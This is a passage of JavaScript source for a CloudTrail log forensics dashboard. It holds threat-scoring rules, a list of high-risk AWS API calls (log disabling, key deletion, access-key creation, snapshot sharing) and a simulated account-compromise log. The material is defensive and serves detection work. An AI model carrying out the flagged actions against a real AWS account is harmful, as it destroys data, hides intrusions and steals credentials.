// Global logs data state
let logsData = [];
let categoryChartInstance = null;

// Pending data   —   staged after file load, before user clicks Run Analysis
let pendingLogs = [];
let pendingFileName = "";

let activeThreatRules = [
    {
        id: "rule_1",
        title: "Console login without Multi-Factor Authentication",
        category: "Identity Risk",
        severity: "High",
        points: 35,
        description: "Detected console logins with MFA disabled.",
        mitigation: "Enforce MFA for all users via AWS SCP.",
        type: "mfa_check"
    },
    {
        id: "rule_2",
        title: "Account Root credential activity observed",
        category: "Privileged User Risk",
        severity: "Critical",
        points: 40,
        description: "Detected actions performed by the Root User.",
        mitigation: "Lock Root credentials away and use IAM identity center.",
        type: "root_activity"
    },
    {
        id: "rule_3",
        title: "Repeated API authorization failures",
        category: "Credential Scanning",
        severity: "Medium",
        points: 25,
        description: "Multiple access denied blocks indicating brute-force privilege scanning.",
        mitigation: "Block the source IP and audit the calling IAM credentials.",
        type: "bruteforce"
    },
    {
        id: "rule_4",
        title: "New credential profile or policy created",
        category: "IAM Configuration",
        severity: "High",
        points: 25,
        description: "IAM credential creations or admin attachments.",
        mitigation: "Verify credential profile creations and delete unmapped access keys.",
        type: "credential_manipulation"
    },
    {
        id: "rule_5",
        title: "Destructive resource deletions observed",
        category: "Data Loss Risk",
        severity: "Critical",
        points: 45,
        description: "Deletion of S3 data stores, policies, users, or CloudTrail logging setups.",
        mitigation: "Check S3 backup archives. Restrict administrative user deletions.",
        type: "deletions"
    },
    {
        id: "rule_6",
        title: "Ransomware and data locking activity signature",
        category: "Ransomware Risk",
        severity: "Critical",
        points: 50,
        description: "Unauthorized KMS key modifications or EBS snapshot exfiltration attempts.",
        mitigation: "Immediately enable/restore KMS keys, remove snapshot share permissions.",
        type: "ransomware"
    },
    {
        id: "rule_7",
        title: "Cryptomining resource hijacking signature",
        category: "Resource Abuse / Mining",
        severity: "High",
        points: 35,
        description: "Launch requests for high-performance instances or ports opened for mining pools.",
        mitigation: "Terminate ec2 instances, revoke network permissions.",
        type: "cryptomining"
    },
    {
        id: "rule_8",
        title: "Data exfiltration or public sharing indicators",
        category: "Data Exfiltration",
        severity: "High",
        points: 35,
        description: "S3 bucket made public or sequential downloads of sensitive business documents.",
        mitigation: "Revert bucket ACLs to private, block access keys.",
        type: "data_exfiltration"
    }
];

// Threat detection events to analyze
const criticalApisList = [
    "DeleteBucket",
    "DeleteBucketPolicy",
    "DeleteUser",
    "DeleteGroup",
    "DeleteRole",
    "DeleteTrail",
    "StopLogging",
    "CreateAccessKey",
    "CreateUser",
    "AttachUserPolicy",
    "AttachGroupPolicy",
    "AttachRolePolicy",
    "PutUserPolicy",
    "PutBucketPolicy",
    "DisableKey",
    "ScheduleKeyDeletion",
    "ModifySnapshotAttribute",
    "RunInstances",
    "AuthorizeSecurityGroupIngress",
    "PutBucketAcl"
];

// Cybersecurity Scenario 1: Access Key Compromise & S3 Data Deletion
const demoIncidentLogs = [
    {
        "eventTime": "2026-06-15T08:12:00Z",
        "eventSource": "signin.amazonaws.com",
        "eventName": "ConsoleLogin",
        "awsRegion": "us-east-1",
        "sourceIPAddress": "198.51.100.45",
        "userAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "userIdentity": {
            "type": "IAMUser",
            "userName": "admin-temp"
        },
        "responseElements": {
            "ConsoleLogin": "Success"
        },
        "additionalEventData": {
            "MFAUsed": "No"
        }
    },
    {
        "eventTime": "2026-06-15T08:15:30Z",
        "eventSource": "iam.amazonaws.com",
        "eventName": "CreateAccessKey",
        "awsRegion": "us-east-1",
        "sourceIPAddress": "198.51.100.45",
        "userAgent": "aws-cli/2.4.5 Python/3.8.8",
        "userIdentity": {
            "type": "IAMUser",
            "userName": "admin-temp"
        },
        "requestParameters": {
            "userName": "admin-temp"
        },
        "responseElements": {
            "accessKey": {
                "accessKeyId": "AKIAIOSFODNN7EXAMPLE",
                "status": "Active"
            }
        }
    },
    {
        "eventTime": "2026-06-15T08:18:22Z",
        "eventSource": "s3.amazonaws.com",
        "eventName": "ListBuckets",
        "awsRegion": "us-east-1",
        "sourceIPAddress": "198.51.100.45",
        "userAgent": "aws-cli/2.4.5 Python/3.8.8",
        "userIdentity": {
            "type": "IAMUser",
            "userName": "admin-temp"
        }
    },
    {
        "eventTime": "2026-06-15T08:20:10Z",
        "eventSource": "s3.amazonaws.com",
        "eventName": "DeleteBucketPolicy",
        "awsRegion": "us-east-1",
        "sourceIPAddress": "198.51.100.45",
        "userAgent": "aws-cli/2.4.5 Python/3.8.8",
        "userIdentity": {
            "type": "IAMUser",
            "userName": "admin-temp"
        },
        "requestParameters": {
            "bucketName": "company-financials-backup"
        },
        "errorCode": "AccessDenied",
        "errorMessage": "Access Denied"
    },
    {
        "eventTime": "2026-06-15T08:21:05Z",
        "eventSource": "s3.amazonaws.com",
        "eventName": "DeleteBucketPolicy",
        "awsRegion": "us-east-1",
        "sourceIPAddress": "198.51.100.45",
        "userAgent": "aws-cli/2.4.5 Python/3.8.8",
        "userIdentity": {
            "type": "IAMUser",
            "userName": "admin-temp"
        },
        "requestParameters": {
            "bucketName": "company-financials-backup"
        },
        "errorCode": "AccessDenied",
        "errorMessage": "Access Denied"
    },
    {
        "eventTime": "2026-06-15T08:21:40Z",
        "eventSource": "s3.amazonaws.com",
        "eventName": "DeleteBucket",
        "awsRegion": "us-east-1",
        "sourceIPAddress": "198.51.100.45",
        "userAgent": "aws-cli/2.4.5 Python/3.8.8",
        "userIdentity": {
            "type": "IAMUser",
            "userName": "admin-temp"
        },
        "requestParameters": {
            "bucketName": "company-public-assets"
        }
    },
    {
        "eventTime": "2026-06-15T08:22:15Z",
        "eventSource": "s3.amazonaws.com",
        "eventName": "DeleteBucketPolicy",
        "awsRegion": "us-east-1",
        "sourceIPAddress": "198.51.100.45",
        "userAgent": "aws-cli/2.4.5 Python/3.8.8",
        "userIdentity": {
            "type": "IAMUser",
            "userName": "admin-temp"
        },
        "requestParameters": {
            "bucketName": "company-financials-backup"
        },
        "errorCode": "AccessDenied",
        "errorMessage": "Access Denied"
    },
    {
        "eventTime": "2026-06-15T08:25:00Z",
        "eventSource": "iam.amazonaws.com",
        "eventName": "DeleteUser",
        "awsRegion": "us-east-1",
        "sourceIPAddress": "198.51.100.45",
        "userAgent": "aws-cli/2.4.5 Python/3.8.8",
        "userIdentity": {
            "type": "IAMUser",
            "userName": "admin-temp"
        },
        "requestParameters": {
            "userName": "sec-monitor"
        }
    }
];

// Cybersecurity Scenario 2: Normal Cloud operations (alice and bob working)
const demoStandardLogs = [
    {
        "eventTime": "2026-06-15T09:05:00Z",
        "eventSource": "signin.amazonaws.com",
        "eventName": "ConsoleLogin",
        "awsRegion": "us-west-2",
        "sourceIPAddress": "103.45.2.19",
        "userAgent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
        "userIdentity": {
            "type": "IAMUser",
            "userName": "alice-dev"
        },
        "responseElements": {
            "ConsoleLogin": "Success"
        },
        "additionalEventData": {
            "MFAUsed": "Yes"
        }
    },
    {
        "eventTime": "2026-06-15T09:08:15Z",
        "eventSource": "s3.amazonaws.com",
        "eventName": "ListBuckets",
        "awsRegion": "us-west-2",
        "sourceIPAddress": "103.45.2.19",
        "userAgent": "aws-sdk-js/3.10.0",
        "userIdentity": {
            "type": "AssumedRole",
            "userName": "alice-dev-role"
        }
    },
    {
        "eventTime": "2026-06-15T09:12:44Z",
        "eventSource": "ec2.amazonaws.com",
        "eventName": "DescribeInstances",
        "awsRegion": "us-west-2",
        "sourceIPAddress": "103.45.2.19",
        "userAgent": "aws-sdk-js/3.10.0",
        "userIdentity": {
            "type": "AssumedRole",
            "userName": "alice-dev-role"
        }
    },
    {
        "eventTime": "2026-06-15T09:18:00Z",
        "eventSource": "signin.amazonaws.com",
        "eventName": "ConsoleLogin",
        "awsRegion": "us-west-2",
        "sourceIPAddress": "204.89.23.4",
        "userAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "userIdentity": {
            "type": "IAMUser",
            "userName": "bob-security"
        },
        "responseElements": {
            "ConsoleLogin": "Success"
        },
        "additionalEventData": {
            "MFAUsed": "Yes"
        }
    },
    {
        "eventTime": "2026-06-15T09:20:10Z",
        "eventSource": "cloudtrail.amazonaws.com",
        "eventName": "DescribeTrails",
        "awsRegion": "us-west-2",
        "sourceIPAddress": "204.89.23.4",
        "userAgent": "aws-cli/2.1.0",
        "userIdentity": {
            "type": "IAMUser",
            "userName": "bob-security"
        }
    }
];

// Helper for handling query parameters and running analysis automatically
function handleAutorun() {
    const urlParams = new URLSearchParams(window.location.search);
    const autorunQuery = urlParams.get('autorun');
    if (!autorunQuery) return;

    const files = autorunQuery.split(",");
    
    // Fetch and parse all files in parallel!
    const fetchPromises = files.map(fileUrl => {
        const trimmedUrl = fileUrl.trim();
        return fetch(trimmedUrl)
            .then(res => {
                if (!res.ok) throw new Error(`Failed to fetch ${trimmedUrl}`);
                return res.text();
            })
            .then(content => {
                let parsedRecords = [];
                try {
                    const uploadedJson = JSON.parse(content);
                    if (uploadedJson.Records && Array.isArray(uploadedJson.Records)) {
                        parsedRecords = uploadedJson.Records;
                    } else if (Array.isArray(uploadedJson)) {
                        parsedRecords = uploadedJson;
                    } else if (typeof uploadedJson === "object" && uploadedJson !== null) {
                        parsedRecords = [uploadedJson];
                    } else {
                        throw new Error("JSON structure does not match CloudTrail format.");
                    }
                } catch (jsonErr) {
                    try {
                        const lines = content.split('\n');
                        const tempRecords = [];
                        for (let i = 0; i < lines.length; i++) {
                            const line = lines[i].trim();
                            if (line) {
                                const parsedLine = JSON.parse(line);
                                if (parsedLine.Records && Array.isArray(parsedLine.Records)) {
                                    tempRecords.push(...parsedLine.Records);
                                } else {
                                    tempRecords.push(parsedLine);
                                }
                            }
                        }
                        if (tempRecords.length > 0) {
                            parsedRecords = tempRecords;
                        } else {
                            throw new Error("No valid JSON records found in file.");
                        }
                    } catch (ndjsonErr) {
                        console.error("JSON parse error:", jsonErr.message, "| NDJSON error:", ndjsonErr.message);
                        throw ndjsonErr;
                    }
                }
                
                // Tag each record with source file name
                parsedRecords.forEach(rec => rec._fileSource = trimmedUrl);
                return { records: parsedRecords, fileName: trimmedUrl };
            });
    });

    Promise.all(fetchPromises)
        .then(results => {
            let allRecords = [];
            let fileNames = [];
            results.forEach(res => {
                allRecords.push(...res.records);
                fileNames.push(res.fileName);
            });

            // Populate dashboard metrics
            populateDashboard(allRecords, fileNames.join(", "));

            // Transition views: hide dropzone, ready panel, and hero banner; show dashboard
            document.getElementById("dropzoneContainer").style.display = "none";
            document.getElementById("readyPanel").style.display = "none";
            document.getElementById("heroBanner").style.display = "none";
            document.getElementById("dashboard").style.display = "block";
            document.getElementById("navRestartBtn").style.display = "inline-flex";
            document.getElementById("scenarioBannerContainer").style.display = "block";
        })
        .catch(err => {
            showStatusToast("danger", "alert-triangle", `Autorun failed: ${err.message}`);
            console.error("Autorun error:", err);
        });
}

// Run setup after DOM is ready
// Threat Rules Manager rendering and logic
function renderRulesList() {
    const container = document.getElementById("rulesListContainer");
    if (!container) return;
    container.innerHTML = "";

    const countBadge = document.getElementById("ruleCountBadge");
    if (countBadge) {
        countBadge.innerText = `${activeThreatRules.length} Rules`;
    }

    if (activeThreatRules.length === 0) {
        container.innerHTML = `<div style="text-align: center; color: var(--text-secondary); padding: 20px 0; font-size: 11px;">No threat detection rules active.</div>`;
        return;
    }

    activeThreatRules.forEach(rule => {
        const item = document.createElement("div");
        item.style.cssText = `
            display: flex;
            justify-content: space-between;
            align-items: center;
            background: var(--bg-card);
            border: 1px solid var(--border-color);
            border-radius: var(--radius-sm);
            padding: 8px 12px;
            gap: 12px;
        `;

        let severityBadgeClass = "status-badge-success";
        if (rule.severity === "Critical" || rule.severity === "High") severityBadgeClass = "status-badge-danger";
        else if (rule.severity === "Medium") severityBadgeClass = "status-badge-warning";

        let matchingDetail = "";
        if (rule.id.startsWith("custom_")) {
            let typeLabel = "API Event Name";
            if (rule.type === "custom_access_denied") typeLabel = "Access Denied";
            else if (rule.type === "custom_identity") typeLabel = "User / Identity";
            else if (rule.type === "custom_source_ip") typeLabel = "Source IP";

            matchingDetail = `<span style="font-size: 9.5px; font-family:'JetBrains Mono',monospace; color: var(--text-secondary); background: var(--bg-app); padding: 1px 4px; border-radius: 3px; margin-left: 6px;">Trigger: ${typeLabel} = ${rule.value}</span>`;
        } else {
            matchingDetail = `<span style="font-size: 9.5px; font-family:'JetBrains Mono',monospace; color: var(--text-secondary); background: var(--bg-app); padding: 1px 4px; border-radius: 3px; margin-left: 6px;">Built-in Engine Rule</span>`;
        }

        item.innerHTML = `
            <div style="display: flex; flex-direction: column; gap: 4px; flex: 1; min-width: 0;">
                <div style="display: flex; align-items: center; gap: 8px; flex-wrap: wrap;">
                    <span style="font-weight: 700; font-size: 12px; color: var(--text-primary);">${rule.title}</span>
                    <span class="status-badge ${severityBadgeClass}" style="font-size: 8px; padding: 1px 4px;">${rule.severity}</span>
                    <span style="font-size: 9px; font-weight: 800; color: var(--text-secondary); background: var(--bg-app); padding: 1px 5px; border-radius: 99px;">${rule.category}</span>
                    ${matchingDetail}
                </div>
                <div style="font-size: 11px; color: var(--text-secondary); line-height: 1.3;">${rule.description}</div>
            </div>
            
            <div style="display: flex; align-items: center; gap: 12px; flex-shrink: 0;">
                <span style="font-weight: 700; font-family:'Space Grotesk',sans-serif; color: var(--primary); font-size: 11.5px;">+${rule.points} pts</span>
                <button class="rule-delete-btn" data-id="${rule.id}" style="background: none; border: none; color: var(--danger); cursor: pointer; display: flex; align-items: center; justify-content: center; padding: 4px; border-radius: 4px; transition: background 0.15s ease;" title="Delete Rule">
                    <i data-lucide="trash-2" style="width:14px; height:14px;"></i>
                </button>
            </div>
        `;

        // Delete button logic
        const delBtn = item.querySelector(".rule-delete-btn");
        delBtn.addEventListener("click", () => {
            activeThreatRules = activeThreatRules.filter(r => r.id !== rule.id);
            showStatusToast("success", "trash", `Successfully deleted rule: "${rule.title}"`);
            renderRulesList();
            
            // Re-evaluate logs if any loaded
            if (logsData.length > 0) {
                populateDashboard(logsData, pendingFileName || "CloudTrail Logs");
            }
        });

        // Hover effect for delete button
        delBtn.addEventListener("mouseover", () => delBtn.style.background = "var(--bg-app)");
        delBtn.addEventListener("mouseout", () => delBtn.style.background = "none");

        container.appendChild(item);
    });

    lucide.createIcons();
}

// ── Export active rules to a downloadable JSON file ──
function exportRulesToJson() {
    const exportData = {
        version: "1.0",
        exportedAt: new Date().toISOString(),
        exportedBy: "CloudTrail Investigator — AWS Forensics Console",
        ruleCount: activeThreatRules.length,
        rules: activeThreatRules
    };
    const blob = new Blob([JSON.stringify(exportData, null, 2)], { type: "application/json" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `threat_rules_${new Date().toISOString().slice(0,10)}.json`;
    a.click();
    URL.revokeObjectURL(url);
    showStatusToast("success", "download", `Exported ${activeThreatRules.length} threat rule(s) to JSON.`);
}

// ── Import rules from a previously exported JSON file ──
function importRulesFromJson(file) {
    if (!file) return;
    const reader = new FileReader();
    reader.onload = (e) => {
        try {
            const data = JSON.parse(e.target.result);
            if (!data.rules || !Array.isArray(data.rules)) {
                showStatusToast("danger", "alert-triangle", "Invalid rules file. Expected a JSON with a 'rules' array.");
                return;
            }
            // Validate each rule has minimal required fields
            const valid = data.rules.filter(r => r.id && r.title && r.type);
            if (valid.length === 0) {
                showStatusToast("danger", "alert-triangle", "No valid rules found in the imported file.");
                return;
            }
            // Merge: avoid duplicate IDs (overwrite existing by same id)
            const existingIds = new Set(activeThreatRules.map(r => r.id));
            let added = 0, skipped = 0;
            valid.forEach(r => {
                if (existingIds.has(r.id)) {
                    // Replace existing rule with imported version
                    const idx = activeThreatRules.findIndex(x => x.id === r.id);
                    if (idx !== -1) activeThreatRules[idx] = r;
                    skipped++;
                } else {
                    activeThreatRules.push(r);
                    added++;
                }
            });
            renderRulesList();
            showStatusToast("success", "upload", `Imported ${added} new rule(s), updated ${skipped} existing rule(s).`);
            // Re-evaluate logs if any loaded
            if (logsData.length > 0) {
                populateDashboard(logsData, pendingFileName || "CloudTrail Logs");
            }
        } catch (err) {
            showStatusToast("danger", "alert-triangle", `Failed to parse JSON file: ${err.message}`);
        }
    };
    reader.readAsText(file);
}

function initRuleManager() {
    const header = document.getElementById("ruleManagerHeader");
    const body = document.getElementById("ruleManagerBody");
    const toggleBtn = document.getElementById("toggleRuleManagerBtn");
    const ruleTypeSelect = document.getElementById("newRuleType");
    const valueLabel = document.getElementById("newRuleValueLabel");
    const valueInput = document.getElementById("newRuleValue");
    const addBtn = document.getElementById("addRuleBtn");

    if (!header || !body || !toggleBtn) return;

    // Toggle manager collapse/expand
    const toggleManager = () => {
        if (body.style.display === "none") {
            body.style.display = "block";
            toggleBtn.innerText = "Collapse Manager";
            toggleBtn.className = "status-badge status-badge-success";
        } else {
            body.style.display = "none";
            toggleBtn.innerText = "Expand Manager";
            toggleBtn.className = "status-badge status-badge-info";
        }
    };
    header.addEventListener("click", toggleManager);
    toggleBtn.addEventListener("click", (e) => {
        e.stopPropagation(); // Prevent duplicate trigger from header click
        toggleManager();
    });

    // Update form labels depending on match type selection
    ruleTypeSelect.addEventListener("change", () => {
        const val = ruleTypeSelect.value;
        if (val === "custom_event_name") {
            valueLabel.innerText = "Event Name (e.g. CreateKeyPair)";
            valueInput.placeholder = "e.g. CreateKeyPair";
            valueInput.disabled = false;
        } else if (val === "custom_access_denied") {
            valueLabel.innerText = "Access Denied Action Trigger";
            valueInput.placeholder = "No value required (Matches all Access Denied blocks)";
            valueInput.value = "AccessDenied";
            valueInput.disabled = true;
        } else if (val === "custom_identity") {
            valueLabel.innerText = "User / Identity Name Substring";
            valueInput.placeholder = "e.g. bob-security";
            valueInput.disabled = false;
            if (valueInput.value === "AccessDenied") valueInput.value = "";
        } else if (val === "custom_source_ip") {
            valueLabel.innerText = "Source IP Address";
            valueInput.placeholder = "e.g. 54.210.12.15";
            valueInput.disabled = false;
            if (valueInput.value === "AccessDenied") valueInput.value = "";
        }
    });

    // Add rule submit logic
    addBtn.addEventListener("click", () => {
        const title = document.getElementById("newRuleTitle").value.trim();
        const category = document.getElementById("newRuleCategory").value.trim() || "Custom Threat";
        const severity = document.getElementById("newRuleSeverity").value;
        const points = parseInt(document.getElementById("newRulePoints").value) || 0;
        const type = ruleTypeSelect.value;
        const value = valueInput.value.trim();
        const description = document.getElementById("newRuleDesc").value.trim() || `Flags events matching '${value}'.`;

        if (!title) {
            showStatusToast("danger", "alert-triangle", "Rule Title cannot be empty.");
            return;
        }
        if (!value && type !== "custom_access_denied") {
            showStatusToast("danger", "alert-triangle", "Matching Value cannot be empty.");
            return;
        }

        const newRule = {
            id: "custom_" + Date.now(),
            title,
            category,
            severity,
            points,
            description,
            mitigation: "Review matching timeline events and restrict permissions for calling IAM keys.",
            type,
            value: type === "custom_access_denied" ? "AccessDenied" : value
        };

        activeThreatRules.push(newRule);
        showStatusToast("success", "shield-alert", `Added custom threat rule: "${title}"`);
        
        // Reset form inputs
        document.getElementById("newRuleTitle").value = "";
        document.getElementById("newRuleCategory").value = "";
        document.getElementById("newRulePoints").value = "25";
        document.getElementById("newRuleDesc").value = "";
        if (type !== "custom_access_denied") {
            valueInput.value = "";
        }

        renderRulesList();

        // Re-evaluate logs if any loaded
        if (logsData.length > 0) {
            populateDashboard(logsData, pendingFileName || "CloudTrail Logs");
        }
    });

    // Export rules button
    const exportBtn = document.getElementById("exportRulesBtn");
    if (exportBtn) {
        exportBtn.addEventListener("click", (e) => {
            e.stopPropagation(); // prevent panel toggle
            exportRulesToJson();
        });
    }

    // Import rules file input
    const importInput = document.getElementById("importRulesInput");
    const importLabel = document.getElementById("importRulesLabel");
    if (importInput) {
        importInput.addEventListener("change", (e) => {
            importRulesFromJson(e.target.files[0]);
            e.target.value = ""; // reset so same file can be re-imported
        });
    }
    if (importLabel) {
        importLabel.addEventListener("click", (e) => e.stopPropagation()); // prevent panel toggle
    }

    // Initial render
    renderRulesList();
}

document.addEventListener("DOMContentLoaded", () => {
    initRuleManager();
    initColorTheme();
    bindEvents();
    lucide.createIcons();
    handleAutorun();
});

// Theme switcher and preferences
function initColorTheme() {
    const savedTheme = localStorage.getItem("app_theme") || "light";
    if (savedTheme === "dark") {
        document.body.classList.add("dark-mode");
    } else {
        document.body.classList.remove("dark-mode");
    }
    toggleIconState(savedTheme);
}

function handleThemeSwitch() {
    let activeTheme = "light";
    if (document.body.classList.contains("dark-mode")) {
        document.body.classList.remove("dark-mode");
        localStorage.setItem("app_theme", "light");
    } else {
        document.body.classList.add("dark-mode");
        localStorage.setItem("app_theme", "dark");
        activeTheme = "dark";
    }
    toggleIconState(activeTheme);

    // Refresh Chart.js label colors
    if (logsData.length > 0) {
        drawAnalyticsChart(logsData);
    }
}

function toggleIconState(theme) {
    const btnIcon = document.getElementById("themeSwitchIcon");
    if (theme === "dark") {
        btnIcon.setAttribute("data-lucide", "sun");
    } else {
        btnIcon.setAttribute("data-lucide", "moon");
    }
    lucide.createIcons();
}

// Bind interactive click handlers
function bindEvents() {
    document.getElementById("themeSwitchToggle").addEventListener("click", handleThemeSwitch);

    // Run Analysis   —   triggers the full dashboard render from staged data
    document.getElementById("runAnalysisBtn").addEventListener("click", () => {
        if (pendingLogs.length === 0) return;
        populateDashboard(pendingLogs, pendingFileName);
        // Hide upload zone & ready panel & hero; show dashboard
        document.getElementById("dropzoneContainer").style.display = "none";
        document.getElementById("readyPanel").style.display = "none";
        document.getElementById("heroBanner").style.display = "none";
        document.getElementById("dashboard").style.display = "block";
        document.getElementById("navRestartBtn").style.display = "inline-flex";
        document.getElementById("scenarioBannerContainer").style.display = "block";
        // Smooth scroll to dashboard
        document.getElementById("dashboard").scrollIntoView({ behavior: "smooth", block: "start" });
    });

    // Restart   —   both from ready panel and from nav
    function doRestart() { resetToInitialState(); }
    document.getElementById("restartBtn").addEventListener("click", doRestart);
    document.getElementById("navRestartBtn").addEventListener("click", doRestart);

    // Links scroll handlers
    const menuLinks = document.querySelectorAll("nav ul a");
    menuLinks.forEach(link => {
        link.addEventListener("click", (e) => {
            const targetId = link.getAttribute("href");
            if (logsData.length === 0) {
                if (targetId !== "#dashboard") {
                    e.preventDefault();
                    showStatusToast("warning", "file-warning", "Please upload a log file and run analysis first.");
                    return;
                }
            }
            menuLinks.forEach(m => m.classList.remove("active"));
            link.classList.add("active");
        });
    });

    // Custom CloudTrail JSON file uploader
    const dropContainer = document.getElementById("dropzone");
    const jsonFileInput = document.getElementById("jsonFile");

    dropContainer.addEventListener("click", () => jsonFileInput.click());
    jsonFileInput.addEventListener("click", (e) => {
        e.stopPropagation();
    });
    
    dropContainer.addEventListener("dragover", (e) => {
        e.preventDefault();
        dropContainer.style.borderColor = "var(--primary)";
        dropContainer.style.backgroundColor = "var(--primary-bg)";
    });

    dropContainer.addEventListener("dragleave", () => {
        dropContainer.style.borderColor = "var(--border-color)";
        dropContainer.style.backgroundColor = "var(--bg-card)";
    });

    dropContainer.addEventListener("drop", (e) => {
        e.preventDefault();
        dropContainer.style.borderColor = "var(--border-color)";
        dropContainer.style.backgroundColor = "var(--bg-card)";
        if (e.dataTransfer.files.length > 0) {
            handleFilesSelection(e.dataTransfer.files);
        }
    });

    jsonFileInput.addEventListener("change", (e) => {
        if (e.target.files.length > 0) {
            handleFilesSelection(e.target.files);
        }
    });

    // Search query matches
    document.getElementById("search").addEventListener("input", runLogSearchFilter);

    // Pill selectors
    const filterPills = document.querySelectorAll(".filter-pill");
    filterPills.forEach(pill => {
        pill.addEventListener("click", (e) => {
            filterPills.forEach(p => p.classList.remove("active"));
            e.target.classList.add("active");
            runLogSearchFilter();
        });
    });

    // Drawer closing bindings
    document.getElementById("closeDrawerBtn").addEventListener("click", hideEventDetails);
    document.getElementById("drawerOverlay").addEventListener("click", hideEventDetails);

    // â”€â”€ PDF Download   —   no alert() popups, professional button loading state â”€â”€
    document.getElementById("exportPdf").addEventListener("click", () => {
        if (logsData.length === 0) {
            showStatusToast("warning", "file-warning", "No logs loaded   —   please run an analysis first.");
            return;
        }

        const btn = document.getElementById("exportPdf");
        // Show loading state on the button itself
        const originalHTML = btn.innerHTML;
        btn.disabled = true;
        btn.innerHTML = `<span class="btn-spinner"></span> Generating PDF...`;
        btn.style.opacity = "0.8";

        const element = document.getElementById("printReport");
        const originalDisplay = element.style.display;
        element.style.display = "block";

        const opt = {
            margin:       [10, 10, 10, 10],          // mm   —   top, right, bottom, left
            filename:     `CloudTrail_Forensics_Report_${new Date().toISOString().slice(0,10)}.pdf`,
            image:        { type: 'jpeg', quality: 0.97 },
            html2canvas:  {
                scale:       1.5,                    // Reduced: was 2, caused right-side clipping
                useCORS:     true,
                logging:     false,
                letterRendering: true,
                scrollY:     0,
                scrollX:     0,
                windowWidth: 794,                    // Matches report-sheet width exactly (A4 at 96dpi)
                width:       794
            },
            jsPDF:        { unit: 'mm', format: 'a4', orientation: 'portrait', compress: true },
            pagebreak:    { mode: ['css', 'avoid-all'], before: '.pdf-page' }
        };

        html2pdf().set(opt).from(element).save()
            .then(() => {
                element.style.display = originalDisplay;
                btn.disabled = false;
                btn.innerHTML = originalHTML;
                btn.style.opacity = "";
                lucide.createIcons();
                showStatusToast("success", "file-check-2", "PDF report downloaded successfully!");
            })
            .catch(err => {
                console.error("PDF export error:", err);
                element.style.display = originalDisplay;
                btn.disabled = false;
                btn.innerHTML = originalHTML;
                btn.style.opacity = "";
                lucide.createIcons();
                showStatusToast("danger", "alert-triangle", `PDF export failed: ${err.message}`);
            });
    });

    // â”€â”€ Print   —   no alert() popups, silently prepares and triggers print â”€â”€
    document.getElementById("printReportBtn").addEventListener("click", () => {
        if (logsData.length === 0) {
            showStatusToast("warning", "file-warning", "No logs loaded   —   please run an analysis first.");
            return;
        }

        const btn = document.getElementById("printReportBtn");
        const originalHTML = btn.innerHTML;
        btn.disabled = true;
        btn.innerHTML = `<span class="btn-spinner"></span> Preparing...`;
        btn.style.opacity = "0.8";

        // Small delay to let browser repaint the button, then print silently
        setTimeout(() => {
            window.print();
            // Restore button after print dialog closes
            btn.disabled = false;
            btn.innerHTML = originalHTML;
            btn.style.opacity = "";
            lucide.createIcons();
        }, 120);
    });

    // â”€â”€ Jump to Top FAB â”€â”€
    const jumpBtn = document.getElementById("jumpTopBtn");
    window.addEventListener("scroll", () => {
        if (window.scrollY > 400) {
            jumpBtn.classList.add("visible");
        } else {
            jumpBtn.classList.remove("visible");
        }
    });
    jumpBtn.addEventListener("click", () => {
        window.scrollTo({ top: 0, behavior: "smooth" });
    });

    // â”€â”€ Keyboard Shortcuts â”€â”€
    document.addEventListener("keydown", (e) => {
        const searchEl = document.getElementById("search");
        const drawerOpen = document.getElementById("drawerPanel").classList.contains("open");

        // Press Esc   —   close drawer or clear search
        if (e.key === "Escape") {
            if (drawerOpen) {
                hideEventDetails();
            } else if (document.activeElement === searchEl && searchEl.value !== "") {
                searchEl.value = "";
                runLogSearchFilter();
            }
            return;
        }

        // Press /   —   focus search bar (only when not typing in another input)
        if (e.key === "/" && document.activeElement !== searchEl &&
            document.activeElement.tagName !== "INPUT" &&
            document.activeElement.tagName !== "TEXTAREA") {
            e.preventDefault();
            searchEl.focus();
        }
    });
}

// Read and parse a single file as a Promise
function parseSingleFile(file) {
    return new Promise((resolve, reject) => {
        const fileReader = new FileReader();
        fileReader.onload = function(event) {
            const content = event.target.result.trim();
            let parsedRecords = [];
            
            try {
                // Try standard single-file JSON parsing first
                const uploadedJson = JSON.parse(content);
                if (uploadedJson.Records && Array.isArray(uploadedJson.Records)) {
                    parsedRecords = uploadedJson.Records;
                } else if (Array.isArray(uploadedJson)) {
                    parsedRecords = uploadedJson;
                } else if (typeof uploadedJson === "object" && uploadedJson !== null) {
                    parsedRecords = [uploadedJson];
                } else {
                    throw new Error("JSON structure does not match CloudTrail format.");
                }
                resolve({ records: parsedRecords, fileName: file.name });
            } catch (jsonErr) {
                // Try parsing as Newline-Delimited JSON (NDJSON)
                try {
                    const lines = content.split(/\r?\n/);
                    const tempRecords = [];
                    for (let i = 0; i < lines.length; i++) {
                        const line = lines[i].trim();
                        if (line) {
                            const parsedLine = JSON.parse(line);
                            if (parsedLine.Records && Array.isArray(parsedLine.Records)) {
                                tempRecords.push(...parsedLine.Records);
                            } else {
                                tempRecords.push(parsedLine);
                            }
                        }
                    }
                    if (tempRecords.length > 0) {
                        resolve({ records: tempRecords, fileName: file.name });
                    } else {
                        throw new Error("No valid JSON records found in file.");
                    }
                } catch (ndjsonErr) {
                    reject(new Error(`Failed to parse ${file.name}: not a valid CloudTrail JSON or NDJSON file.`));
                }
            }
        };
        fileReader.onerror = () => reject(new Error(`Error reading file ${file.name}`));
        fileReader.readAsText(file);
    });
}

// Handle multiple file selections, parse them concurrently, and stage aggregated logs
function handleFilesSelection(files) {
    if (!files || files.length === 0) return;
    
    const filePromises = Array.from(files).map(file => parseSingleFile(file));
    
    Promise.all(filePromises)
        .then(results => {
            let allRecords = [];
            let fileNames = [];
            results.forEach(res => {
                res.records.forEach(rec => rec._fileSource = res.fileName);
                allRecords.push(...res.records);
                fileNames.push(res.fileName);
            });
            
            if (allRecords.length === 0) {
                showStatusToast("danger", "alert-triangle", "No log events found in selected files.");
                return;
            }
            
            const combinedFileNames = fileNames.join(", ");
            stageLogsForAnalysis(allRecords, combinedFileNames);
        })
        .catch(err => {
            showStatusToast("danger", "alert-triangle", err.message);
            console.error("Multi-file parse error:", err);
        });
}

// Read uploaded JSON log file (legacy support for single file calls)
function parseUploadedFile(file) {
    handleFilesSelection([file]);
}

// Stage parsed records in the pending buffer and show the confirmation panel
function stageLogsForAnalysis(records, fileName) {
